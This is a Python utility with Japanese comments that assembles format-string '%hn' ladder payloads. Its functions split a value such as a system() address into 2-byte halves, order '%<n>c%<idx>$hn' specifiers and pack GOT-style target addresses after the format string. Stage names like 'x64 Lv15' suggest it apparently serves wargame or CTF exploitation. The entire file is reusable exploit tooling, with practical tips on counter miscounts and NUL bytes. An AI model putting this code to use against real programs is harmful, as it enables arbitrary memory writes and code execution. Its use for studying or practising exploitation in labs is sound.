#!/usr/bin/python3
# -*- coding: utf-8 -*-
"""書式文字列の `%hn` ラダーを組み立てる。

同じ組み立てが段階ごとに写経されていて、実際にバグを2回踏んだ（x64 の Lv15 と
aarch64 の Lv12）。ここに1つだけ実装を置き、段階からはこれを呼ぶ。

要点は「出力した文字数の累計」で値を書くこと。`%<delta>c` は delta 文字を出力し、
`%<idx>$hn` はその時点の累計を下位 2 バイトとして書き込む。**delta が 0 のとき
`%0c` を出すと 1 文字出力されてカウンタがずれる**ので、その場合は `%c` を付けずに
`%<idx>$hn` だけを出す（実測: これで GOT に入る値が 2 ずつ大きくなった）。

ポインタ（書き込み先アドレス）は書式文字列の後ろに 8 バイト境界で並べる。アドレスに
`0x00` が入っていても、可変長引数は書式の解析ではなくスタックから読まれるので、
書式指定子を `0x00` より前に置いておけば生きている。
"""
import struct

HALF = 2


def halves_of(value, n):
    """value を 2 バイトずつ n 個に分解する（下位から）。"""
    return [(value >> (16 * i)) & 0xFFFF for i in range(n)]


def ladder(value, n):
    """出力順の (half_index, target, delta) を返す。

    delta は「その %hn の前に出力すべき文字数」。累計が単調増加になるよう、
    target の小さい順に並べる。
    """
    hs = halves_of(value, n)
    order = sorted(range(n), key=lambda i: hs[i])
    steps, cur = [], 0
    for i in order:
        steps.append((i, hs[i], hs[i] - cur))
        cur = hs[i]
    return steps


def build_payload(value, addrs, first_index, ptr_offset=None, filler=b"A",
                  terminate=False, n=None):
    """`%hn` ラダーのペイロードを組み立てる。

    value      : 書き込む値（system のアドレス等）
    addrs      : 書き込み先アドレス。addrs[i] に value の i 番目の 2 バイトを書く
    first_index: addrs[0] が何番目の可変長引数か（addrs[i] は first_index + i）
    ptr_offset : ポインタを置くペイロード内オフセット（8 の倍数であること）
    filler     : 隙間を埋めるバイト
    terminate  : 書式の直後に NUL を置く（scanf("%s") で余計な文字を出させない）
    """
    if n is None:
        n = len(addrs)
    if len(addrs) != n:
        raise ValueError("addrs の数と n が合わない")
    steps = ladder(value, n)

    spec = b""
    for i, _target, delta in steps:
        if delta:
            spec += b"%" + str(delta).encode() + b"c"
        spec += b"%" + str(first_index + i).encode() + b"$hn"

    head = spec + (b"\x00" if terminate else b"")
    if ptr_offset is None:
        ptr_offset = (len(head) + 7) // 8 * 8
    if ptr_offset % 8:
        raise ValueError("ptr_offset は 8 の倍数にする（引数は 8 バイト単位で読まれる）")
    if len(head) > ptr_offset:
        raise ValueError(f"書式が長すぎる（{len(head)} > {ptr_offset}）")

    body = head + filler * (ptr_offset - len(head))
    for a in addrs:
        body += struct.pack("<Q", a)
    return body


def written_values(payload):
    """組み立てたペイロードから「%hn が書き込む累計」を読み直す（テスト用）。

    書式部分だけを走査して、各 `%hn` の時点の累計文字数を返す。
    """
    out, printed = [], 0
    i = 0
    b = payload
    while i < len(b):
        if b[i:i + 1] != b"%":
            printed += 1
            i += 1
            continue
        j = i + 1
        num = b""
        while j < len(b) and b[j:j + 1].isdigit():
            num += b[j:j + 1]
            j += 1
        if b[j:j + 1] == b"c":
            printed += int(num) if num else 1
            i = j + 1
            continue
        if b[j:j + 1] == b"$" and b[j + 1:j + 3] == b"hn":
            out.append((int(num), printed))     # (引数番号, 書き込まれる値)
            i = j + 3
            continue
        printed += 1                             # その他の % はそのまま1文字扱い
        i += 1
    return out
